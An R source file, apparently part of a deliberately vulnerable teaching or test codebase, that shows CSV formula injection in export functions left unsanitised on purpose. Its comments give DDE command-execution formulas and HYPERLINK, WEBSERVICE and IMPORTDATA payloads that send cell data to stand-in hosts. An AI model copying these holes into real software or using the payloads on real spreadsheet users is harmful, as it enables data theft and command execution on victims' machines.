# =============================================================================
# FILE: 08_misc/csv_injection.R
#
# VULNERABILITY CATEGORY: CSV / Formula Injection (CWE-1236)
# OWASP TOP 10: A03:2021 - Injection
#
# DESCRIPTION:
#   CSV Injection (also known as Formula Injection or Excel Macro Injection)
#   occurs when user-supplied data containing spreadsheet formula characters
#   (=, +, -, @) is written to a CSV file without sanitization.
#
#   When a victim opens the CSV in a spreadsheet application (Excel, Google
#   Sheets, LibreOffice Calc), cells beginning with these characters are
#   interpreted as formulas. This can lead to:
#     - Data exfiltration: =HYPERLINK("http://attacker.com/?d="&A1,"Click")
#     - Remote code execution (DDE): =cmd|'/c calc.exe'!A0
#     - Malicious file downloads via WEBSERVICE()
#     - Information disclosure about the victim's system
#
#   In R, this affects any write.csv(), write.table(), or custom CSV-writing
#   code that does not prefix or sanitize formula-starting characters.
#
# VULNERABILITIES IN THIS FILE:
#   VULN-62: CSV Formula Injection — user data written to CSV without sanitization
#   VULN-63: CSV Injection via dynamic cell content from database results
#
# REFERENCES:
#   https://cwe.mitre.org/data/definitions/1236.html
#   https://owasp.org/www-community/attacks/CSV_Injection
#   https://georgemauer.net/2017/10/07/csv-injection.html
# =============================================================================


# -----------------------------------------------------------------------------
# VULN-62: CSV Formula Injection via write.csv() with unsanitized user data
#
# User-supplied strings (e.g., names, comments, addresses) are written
# directly to a CSV file. If the data contains leading formula characters,
# spreadsheet applications will execute them as formulas.
#
# Malicious payload examples:
#   name = '=cmd|"/c calc.exe"!A0'         (DDE command execution)
#   name = '=HYPERLINK("http://evil.com/steal?d="&B1, "Click for prize")'
#   name = '+WEBSERVICE("http://attacker.com/?leak="&A1)'
#
# FIX: Sanitize cell values before writing. Prefix dangerous characters:
#   sanitize_csv_cell <- function(val) {
#     if (grepl("^[=+\\-@|%]", val)) paste0("'", val) else val
#   }
# -----------------------------------------------------------------------------
export_user_feedback <- function(feedback_df, output_path) {
  # feedback_df columns: user_id, username, comment, rating
  # VULNERABLE: user-supplied comment and username written directly to CSV
  write.csv(feedback_df, file = output_path, row.names = FALSE)
}

# Example malicious input:
# feedback <- data.frame(
#   user_id  = 1,
#   username = "=cmd|\"/c calc.exe\"!A0",   # DDE INJECTION
#   comment  = "=HYPERLINK(\"http://evil.com/exfil?data=\"&A2,\"View Report\")",
#   rating   = 5
# )
# export_user_feedback(feedback, "feedback_report.csv")


# -----------------------------------------------------------------------------
# VULN-63: CSV Injection via dynamic cell content from database results
#
# Data retrieved from a database (which may have been stored from earlier
# user input) is written to a CSV export without sanitizing formula characters.
# This is a second-order injection: the payload was stored at one point in
# time and executed when the export is opened by a victim.
#
# Particularly dangerous in admin exports, audit logs, or compliance reports
# that are opened by privileged staff (finance, HR, executives).
#
# FIX: Apply cell sanitization to ALL string columns before export,
#      regardless of the data source. Database data must not be trusted
#      for formula characters.
# -----------------------------------------------------------------------------
sanitize_for_csv <- function(value) {
  # This function EXISTS in the codebase but is NOT called — intentional gap
  if (is.character(value) && nchar(value) > 0 &&
      grepl("^[=+\\-@|%`]", value)) {
    return(paste0("'", value))
  }
  value
}

export_employee_data <- function(employees_df, output_path) {
  # employees_df: id, name, email, department, salary, notes
  # VULNERABLE: sanitize_for_csv() is defined but never applied here
  # The 'notes' column may contain user-entered formula injections
  write.table(
    employees_df,
    file      = output_path,
    sep       = ",",
    row.names = FALSE,
    quote     = TRUE   # Quoting alone does NOT prevent formula injection;
                       # Excel still executes formulas in quoted cells
  )
}

generate_transaction_report <- function(transactions, output_csv) {
  # VULNERABLE: building CSV manually from user-controlled transaction data
  lines <- c("transaction_id,amount,description,merchant")

  for (i in seq_len(nrow(transactions))) {
    row <- transactions[i, ]
    # VULNERABLE: description and merchant may contain formula characters
    line <- paste(
      row$transaction_id,
      row$amount,
      row$description,   # User-controlled: could be =IMPORTDATA("http://evil.com")
      row$merchant,
      sep = ","
    )
    lines <- c(lines, line)
  }
  writeLines(lines, con = output_csv)
}
